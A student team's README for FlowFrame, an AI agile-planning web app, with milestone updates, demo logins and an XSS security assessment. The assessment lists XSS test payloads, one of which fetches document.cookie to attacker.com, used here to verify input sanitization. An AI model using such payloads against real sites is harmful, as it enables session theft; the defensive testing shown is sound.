# FlowFrame Demo Login Credentials

For TA testing, use the following accounts to log in:

**Product Manager Account**

- **Email:** manager@flowframe.com
- **Password:** Manager123

**Developer Account**

- **Email:** monicacarr@stewart.com
- **Password:** Designer123

> _Note: These accounts are seeded in the database. If you need more roles or encounter login issues, please check the backend seed script or contact the team._


#### 5. **Real-Time Collaborative Kanban Board**

- **Feature**: Interactive drag-and-drop board with role-based access control
- **Technical Implementation**: Redux state management with real-time backend synchronization
- **Demo Action**: Drag tasks between columns and show role-based views (PM vs Developer)
- **Impact**: Live collaboration with proper state persistence

<img width="1428" alt="Screenshot 2025-08-01 at 10 13 57 PM" src="https://github.students.cs.ubc.ca/CPSC455-2025S/team08/assets/22407/01bfc5e4-217c-47cb-a380-02486331aabd">

_Real-time Kanban board showing task management across different status columns (To Do, In Progress, Done). The interface supports drag-and-drop functionality, role-based access control, and displays task details with assignee information and priority indicators._

```markdown
## Updated Goals Status

### Minimal Requirements (All Completed)

- **Epic-to-Task AI Generation**: LLM-powered conversion with structured output validation
- **Sprint Auto-Categorization**: Dependency-aware scheduling with story point management
- **Kanban Task Board**: Real-time drag-and-drop interface with state persistence
- **Manual Override Task Management**: Reassignment and reschedule capabilities
- **User Authentication & Role Management**: Secure login with role-based access control

### Standard Requirements (All Completed)

- **Search, Filter & Tag System**: Comprehensive task filtering and search functionality
- **Task Dependency Visualization**: Dependency tracking and visualization in sprint planning
- **Task Comments & Edit History**: Full comment system with edit tracking
- **AI Reassignment Engine**: Automatic task reassignment based on workload and delays
- **AI-Based Task Assignment**: ML-powered assignment using semantic similarity scoring

### Stretch Requirements (2 of 3 Completed)

- **RAG-Based Task Generation**: Fully implemented with ChromaDB and semantic search
- **Smart Daily Summary Alerts**: Dropped due to scope constraints and focus on core features
- **Developer Profile Dashboard**: Complete analytics dashboard with performance metrics

## Updated Non-Trivial Elements

### Completed Elements

- **RAG Document Processing**: ChromaDB integration with semantic embeddings for company context
- **LLM-Powered Task Generation**: Multi-provider support (OpenAI, Gemini, Together AI) with structured output
- **ML-Based Auto-Assignment**: Sentence transformer embeddings with multi-factor scoring algorithm
- **Intelligent Sprint Categorization**: Dependency-aware scheduling with story point management
- **Collaborative Kanban**: Real-time drag-and-drop with role-based access control
- **Cross-Slice State Coordination**: Redux state management with backend synchronization
- **Semantic Duplication Check**: Prevents generation of semantically similar tasks

### Dropped Elements

- **Smart Daily Summary Alerts**: Dropped due to scope constraints and focus on core AI/ML features
  - **Reason**: Team prioritized RAG integration and ML assignment over notification systems
  - **Impact**: No impact on core functionality; alerts can be added in future iterations

## M5 Highlights

### New Features Added

- **Multi-LLM Provider Support**: Added Google Gemini 2.0 alongside OpenAI and Together AI
- **Enhanced RAG Integration**: Improved document processing with better error handling and fallback mechanisms
- **Improved ML Assignment**: Enhanced scoring algorithm with better workload balancing
- **Better Error Handling**: Comprehensive error handling for all LLM providers with graceful fallbacks
- **Personalized Developer Dashboard**: "For You" page for developers, including filters for their own tickets, viewed tickets, and worked-on tickets

### Technical Improvements

- **Environment Variable Configuration**: Flexible LLM provider switching via environment variables
- **Enhanced Security**: Improved input sanitization and XSS protection across all components
- **Performance Optimization**: Better state management and reduced API calls
- **Docker Configuration**: Updated docker-compose with Gemini support

### Bug Fixes

- **P0/P1 Bugs**: All critical bugs resolved
- **P2/P3 Bugs**: All high-priority bugs resolved or marked as "Won't Fix" with documentation
- **P4/P5 Bugs**: Minor bugs resolved or documented with explanation

### No Features Dropped

All planned features from M0 proposal were successfully implemented except for Smart Daily Summary Alerts, which was intentionally dropped to focus on core AI/ML capabilities.


---

# Milestone 4

## App Summary

**FlowFrame** is an AI-assisted agile project planning platform for software development teams. It takes high-level epics and generates detailed tasks using machine learning based on your companys context (rag model used), assigning them intelligently to developers based on skills and workload. The tool supports sprint planning, Kanban task management, and developer dashboards — all within a collaborative, AI-augmented workflow.

---

## Standard Goals Progress

| Goal                                  | Status         |
| ------------------------------------- | -------------- |
| Epic-to-Task AI Generation            | Completed      |
| Sprint Auto-Categorization            | Completed      |
| Kanban Task Board                     | Completed      |
| Manual Task Reassignment              | Completed      |
| User Authentication & Role Management | Completed      |
| Search, Filter & Tag System           | Completed      |
| Task Dependency Visualization         | Completed      |
| Task Comments                         | Completed      |
| AI-Based Task Assignment              | Completed      |
| Edit History                          | In Development |

---

## Stretch Goals Progress

| Stretch Goal                | Status      | Implementation Plan |
| --------------------------- | ----------- | ------------------- |
| RAG-Based Task Generation   | Completed   | Integrated with LLM |
| Smart Daily Summary Alerts  | Not Started | Dropped             |
| Developer Profile Dashboard | Completed   | Implemented         |

## Non-Trivial Elements

| Feature / Component                        | Description                                                             | Status    |
| ------------------------------------------ | ----------------------------------------------------------------------- | --------- |
| AI Epic-to-Task Generator                  | LLM-powered generation of 4–10 granular tasks from a single epic input  | Completed |
| AI Task Assignment                         | Embedding-based similarity between dev profiles and tasks               | Completed |
| Sprint Allocation Engine                   | Story point caps + dependency-aware auto-scheduling                     | Completed |
| Drag-and-Drop Kanban Board                 | Real-time UI with Redux + backend sync                                  | Completed |
| Cross-Slice State Coordination             | `aiEpic` and `project` slices sync state for approvals & modifications  | Completed |
| RAG Integration for Company-Specific Tasks | RAG pipeline to enhance AI output with internal docs                    | Completed |
| Sementic duplication check                 | Checks and does not incluse semantically similar tasks generated by LLM | Completed |

---

## XSS Security Assessment

### Summary

We tested all major input points in the app using common XSS payloads. No successful script execution was observed thanks to browser validation, React's escaping, and newly added sanitization middleware.

### Input Points Tested

| Input Field             | Example Payload                               | Behavior                                                | Vulnerable? |
| ----------------------- | --------------------------------------------- | ------------------------------------------------------- | ----------- |
| Login – Email           | `<script>alert('XSS')</script>`               | Blocked by email format validation                      | No          |
| Sign-up – Name Fields   | `<script>alert('XSS')</script>`               | Stored but not executed; now sanitized                  | No          |
| Epic Description        | `<img src=x onerror=alert('XSS')>`            | Rendered as plain text                                  | No          |
| Backlog Search          | `" autofocus onfocus=alert('SRCH')"`          | Used only in memory; not rendered                       | No          |
| Email field             | `<script>alert('XSS')</script>`               | Rejected: not a valid email address                     | No          |
| Email field             | `xss@test.com<script>alert('XSS')</script>`   | Rejected: invalid email format after `@`, not submitted | No          |
| Email field             | `xss"><script>alert('XSS')</script>@test.com` | Rejected: invalid email format, not rendered            | No          |
| Email field             | `"><img src=x onerror=alert('XSS')>@mail.com` | Rejected by browser’s email validation, not processed   | No          |
| Epic description        | `<script>alert('XSS')</script>`               | Shown as text in task description, no alert             | No          |
| Epic description        | `<img src=x onerror=alert('XSS')>`            | Rendered as plain text, no script executed              | No          |
| Epic description        | `<svg onload=alert('XSS')>`                   | Rendered as plain text, no script executed              | No          |
| Epic description        | `"><script>alert('XSS')</script>`             | Rendered as plain text, no script executed              | No          |
| Epic description        | `<a href="javascript:alert('XSS')">X</a>`     | Rendered as text, not an active link                    | No          |
| Task Title              | <script>alert('TITLE')</script>               | Rendered as plain text; script not executed             | No          |
| Task Description        | <script>alert('DESC')</script>                | Displayed as text; script tags not interpreted          | No          |
| Task Title (Edit)       | <img src=x onerror=alert('EDIT1')>            | Rendered as text, not parsed as HTML                    | No          |
| Task Description (Edit) | " onload=alert('EDIT2')                       | Displayed as part of text input; not executed           | No          |
| Comments/Notes          | <svg onload=alert('COMMENT')>                 | Shown as text; special characters escaped/sanitized     | No          |

# Task Details Page – Input Sanitization & Security Report

## Summary

Input sanitization has been implemented across the **Task Details** page to prevent Cross-Site Scripting (XSS) attacks. All HTML tags are stripped from user inputs before database storage, ensuring that malicious scripts cannot be executed in the browser.

## Input Points Protected

The following user input fields are sanitized:

- **Task Title** – Text input (task edit)
- **Task Description** – Textarea input (task edit)
- **Comment Text** – Textarea input (comment creation)
- **Task Creation** – Title and description fields

## Implementation Details

Sanitization is enforced in the backend via middleware applied to task-related routes:

**Sanitized Endpoints** (`server/src/routes/tasks.js`):

- `POST /api/tasks` – sanitizes `title`, `description`
- `PUT /api/tasks/:taskId` – sanitizes `title`, `description`
- `POST /api/tasks/:taskId/comments` – sanitizes `text`

**Library Used**: `DOMPurify`  
**Sanitization Config**: `ALLOWED_TAGS: []`  
→ This configuration strips **all HTML tags** and **embedded script content**.
XSS Payloads Tested

## Testing Results

**XSS Payloads Tested**:

```html
<script>
  alert("XSS");
</script>
<img src="x" onerror="alert('XSS')" />
<svg onload="alert('XSS')">
  <iframe src="javascript:alert('XSS')"></iframe>
  <script>
    fetch('http://attacker.com?cookie='+document.cookie)
  </script>
</svg>
```

## Test Results

All input fields passed security testing:

- **Task Title**: **PASSED** – Script content completely removed
- **Task Description**: **PASSED** – XSS content completely removed
- **Comment Text**: **PASSED** – Script content completely removed

---

## Database Verification

- No HTML tags stored in the database
- Only sanitized text content persisted
- No script execution when displaying content

---

## Security Status

**All input sanitization tests passed successfully.**

### Mitigation Efforts

## Sign Up Page:

- Added `sanitizeBody` middleware for all form submissions involving user input.
- Used email format validators and express’s `normalizeEmail` utility.
- Avoided rendering raw HTML from user input – React escapes all content by default.
- Passwords are hashed and never displayed; no sanitization needed.
- Added server-side input sanitization using sanitizeBody middleware to strip HTML tags and malicious scripts before database storage.

## Task Creation/Editing:

- Task titles and descriptions are sanitized on both creation and update endpoints.
- If a field contains only HTML tags, the content is removed and a validation error is returned.
- React's built-in JSX escaping provides additional client-side protection by automatically escaping special characters when rendering user content.
- For any future rich text features, a whitelist-based HTML sanitizer (like DOMPurify) should be implemented instead of using dangerouslySetInnerHTML.

### Additional Notes

Task priority and status fields use dropdown selections, eliminating direct text input vectors.
Estimated hours field accepts only numeric input with client-side validation.
Assignee selection uses a dropdown of existing users, preventing injection through this field.

---

# M4 Highlights – What’s New Since Milestone 3

### AI & Backend Improvements

- Implemented **developer dashboard** for profile management and task history.
- Integrated RAG for company-specific tasks.
- Fixed issue to not overwrite existing tasks during new epic generations.
- Fixed isssue where the name of same developer is not shown in list of alternative candidates.
- Improved the Assignment Result Modal; it now includes detailed tooltips explaining why a developer was chosen (reasoning). Plus, users can now access the modal anytime by clicking the “i” icon next to the assignee’s name.
- Fixed forget password screen.
- Modify top performer to use story points instead of number of tasks completed
- Implemented loading state for auto assign all
- Fixed Completed sprint button on sprint management page

### Security

- Conducted XSS vulnerability assessment across all major input points.
- Sanitized all relevant form fields and added backend input filters by implementing a sanitization middleware that removes javascript tags from inputs
- Verified all text rendering escapes HTML characters.

# Milestone 3

## Test Suite

All unit & integration tests live under server/tests/.

https://github.students.cs.ubc.ca/CPSC455-2025S/team08/tree/main/flow-frame/server/tests/

### Run from the CLI

`cd flow-frame/server && npm install && npm test`

An interactive HTML report is generated at
`flow-frame/server/mochawesome-report/mochawesome.html.`

Open the file in your browser:

### macOS

`open mochawesome-report/mochawesome.html`

# FlowFrame – Milestone 2 Update

## Summary of Changes Since Milestone 1

### Backend Enhancements

- User Authentication

  - Implemented JWT-based authentication system.
  - Protected backend routes that require valid tokens.
  - Mongoose models for `User`, `Project`, `Sprint`, `Feature`, and `Task` established and linked via ObjectIDs.

- Modular REST API

  - CRUD APIs for `/auth`, `/projects`, `/sprints`, `/features`, `/tasks`.
  - Error handling for invalid inputs and ID mismatches.
  - AI simulation endpoint set up for frontend integration.

- MongoDB Integration
  - All data stored in MongoDB Atlas.
  - Populated relationships for easier querying and rendering on the frontend.

### Redux & State Management

- **Redux Store Design**

  - The Redux store is split into two major slices: `aiEpic` and `project`.
    - `aiEpic` handles **AI-generated but unapproved** data (used on the Epic Planning page).
    - `project` manages the **finalized, approved** data rendered on the Kanban Board.

- **aiEpic Slice**

  - Used for previewing and modifying AI-generated sprints, features, and tasks before approval.
  - Reducers:
    - `addTask`: Adds a new task to an existing or new feature within a sprint.
    - `updateTaskById`: Updates a task and migrates it if the feature or sprint changes. Automatically cleans up empty features and updates sprint references.
    - `deleteTaskById`: Deletes a task, and if the feature becomes empty, removes the feature and detaches it from its sprint.
    - `updateFeatureById`: Allows inline updates to feature metadata like title or description.
    - `deleteFeatureById`: Deletes a feature and all its tasks from a given sprint.
  - Async Thunks:
    - `fetchAIEpic`: Fetches dummy AI-generated epics from the backend.

- **project Slice**

  - Represents the structure and data for the finalized project and drives the Kanban view.
  - Reducers:
    - `updateTaskStatus`: Updates task status during drag-and-drop operations.
  - Async Thunks:
    - `fetchProjectData`: Loads project data for display on the Boards page.
    - `createProject`: Sends selected sprints/features/tasks from `aiEpic` to the backend to create a finalized project.
    - `createTask`, `createFeature`: Backend CRUD for new tasks and features.
    - `updateTask`: Updates tasks and manages cross-feature movement in state.
    - `deleteTask`: Fully removes task from state and cleans up feature/task references.

- **Inter-Slice Coordination**
  - The `createProject` thunk in `projectSlice` reads from the `aiEpic` slice to construct a payload for saving finalized data.
  - Both slices handle edge cases like:
    - Automatic deletion of empty features.
    - Feature migration across sprints.
    - Task reassignment preserving state consistency.

### Frontend Improvements

- **Epic Page Refactor**

  - Moved epic input from Home Page to Epic Page for contextual clarity.
  - AI-generated tasks are displayed immediately below the input, forming a tight feedback loop.

- **Task Lifecycle Logic**

  - Full support for task creation, editing, deletion from the Epic Page.
  - Dynamic UI shows or hides fields based on whether the task is being assigned to a new or existing feature.

- **Task Modal Enhancements**

  - Modal used for both task editing and creation.
  - When creating a task under a new feature, additional inputs are conditionally rendered.
  - Modal state management is connected to Redux reducers (`addTask`, `updateTaskById`).

- **Kanban Board**

  - After approval, data is sent to the backend and loaded in the Boards page via `projectSlice`.
  - Real-time drag-and-drop updates task status.
  - All state transitions are synced with Redux and persisted via backend calls on unmount.

- **Edge Case Handling**
  - Deleting the last task in a feature removes the feature from the sprint.
  - Features are preserved across sprints unless completely unused.
  - State is normalized using task/feature/sprint maps keyed by ID.

### AI/ML Integration

- **LLM Provider Configuration**

  - Configurable LLM provider support: OpenAI GPT-4o-mini (default), Google Gemini 2.0, or Together AI Llama-3.3-70B
  - Environment variable switching: Set `LLM_PROVIDER=openai`, `LLM_PROVIDER=gemini`, or `LLM_PROVIDER=together`
  - Fallback system: Automatically falls back to Together AI if other provider keys are not provided
  - Epic-to-Task generation using semantic understanding and context-aware prompting

- **Task Assignment Model**

  - Implemented using MiniLM-L6-v2 to embed task descriptions and developer profiles.
  - Cosine similarity scoring formula:
    - 40% Skill match (semantic similarity between task and developer skills)
    - 25% Workload availability (current capacity vs max workload)
    - 20% Experience relevance (seniority matching with task priority)
    - 15% Priority alignment (high-priority tasks to senior developers)

- **Retrieval-Augmented Generation (Completed)**
  - RAG pipeline using ChromaDB for indexing company-specific documents
  - Semantic search over uploaded documents to enhance task generation context
  - Document processing: PDF, Word, PowerPoint, Excel, and image files supported
  - Context-aware task generation using document embeddings

### Deployment Pipeline

- **Dockerized Full Stack**

  - Frontend, backend, and MongoDB run in isolated containers.
  - One-command deployment via Docker Compose.
  - To run the project, run the following command in the root directory:
  - `docker-compose up --build`

- **Environment Configuration**
  - **OpenAI Setup (Recommended)**: Set `OPENAI_API_KEY` environment variable
  - **Gemini Setup**: Set `GEMINI_API_KEY` environment variable
  - **Together AI Setup**: Use default configuration or set `TOGETHER_AI_KEY`
  - **LLM Provider Switch**: Set `LLM_PROVIDER=openai` (default), `LLM_PROVIDER=gemini`, or `LLM_PROVIDER=together`
  - **Examples**:
    - `OPENAI_API_KEY=your_key_here docker-compose up --build`
    - `GEMINI_API_KEY=your_key_here LLM_PROVIDER=gemini docker-compose up --build`

---

# Milestone 5: Final Release

## Demo

FlowFrame's final demo showcases the complete AI-powered agile workflow from epic input to sprint execution. The demo highlights five key technical implementations that demonstrate the platform's sophisticated capabilities.

### Key Demo Features

#### 1. **RAG-Enhanced Task Generation**

- **Feature**: Upload company documents (API specs, architecture diagrams, workflows) to the Knowledge Base
- **Technical Implementation**: Documents are processed through RAG pipeline with semantic embeddings stored in ChromaDB
- **Demo Action**: Upload a document and show how AI generates context-aware tasks that match company standards
- **Impact**: Tasks include company-specific technical standards and terminology

<img width="1429" alt="image" src="https://github.students.cs.ubc.ca/CPSC455-2025S/team08/assets/22407/74043492-dc80-4888-9d8e-183ab77e78a4">

_Knowledge Base interface showing document upload and management capabilities. Users can upload company documents (API specs, requirements, design guidelines) which are processed through the RAG pipeline for context-aware task generation._

#### 2. **LLM-Powered Epic-to-Task Breakdown**

- **Feature**: Convert high-level epics into 4-10 granular, actionable tasks
- **Technical Implementation**: Multi-provider LLM support (OpenAI GPT-4o-mini, Google Gemini 2.0, Together AI)
- **Demo Action**: Enter epic "Create e-commerce website" and show AI-generated task list with editing capabilities
- **Impact**: Structured output with titles, descriptions, estimates, and story points

<img width="1470" alt="Screenshot 2025-07-31 at 6 41 26 PM" src="https://github.students.cs.ubc.ca/CPSC455-2025S/team08/assets/22407/4b07d238-03e4-4e04-8501-38c62c05e290">

_Epic input interface showing AI-powered task generation. Users can describe their epic in detail and attach company documents, which are then processed by the LLM to generate structured, actionable tasks with proper estimates and priorities._

#### 3. **ML-Based Intelligent Task Assignment**

- **Feature**: Automatically assign tasks to developers based on skills, workload, and experience
- **Technical Implementation**: Sentence transformer embeddings with multi-factor scoring algorithm
- **Demo Action**: Click "Auto Assign" to show developer names populating beside each task
- **Impact**: 40% skill match + 25% workload + 20% experience + 15% priority alignment

<img width="1470" alt="Screenshot 2025-07-20 at 6 11 02 PM" src="https://github.students.cs.ubc.ca/CPSC455-2025S/team08/assets/22407/432a3fc5-4a7a-4d77-89b5-bbb7d2fba50e">

_ML assignment modal showing intelligent task assignment with confidence scoring. The system displays assignment reasoning (skill match, experience fit, workload availability, priority alignment) and alternative candidates with their match percentages._

#### 4. **Sprint Auto-Categorization with Dependency Analysis**

- **Feature**: Group tasks into optimized sprint plans considering story points and dependencies
- **Technical Implementation**: Dependency-aware scheduling with story point caps and overflow handling
- **Demo Action**: Show sprint plan view with hover details for story points and dependencies
- **Impact**: Balanced sprints with proper task sequencing

<img width="1026" alt="Screenshot 2025-07-31 at 6 42 49 PM" src="https://github.students.cs.ubc.ca/CPSC455-2025S/team08/assets/22407/d4393d76-0888-4a1e-a35f-5a8aefe80965">

_Sprint breakdown interface showing intelligent task categorization. The system automatically groups tasks into sprints based on story points, dependencies, and time estimates, with features and tasks properly organized in a hierarchical structure._
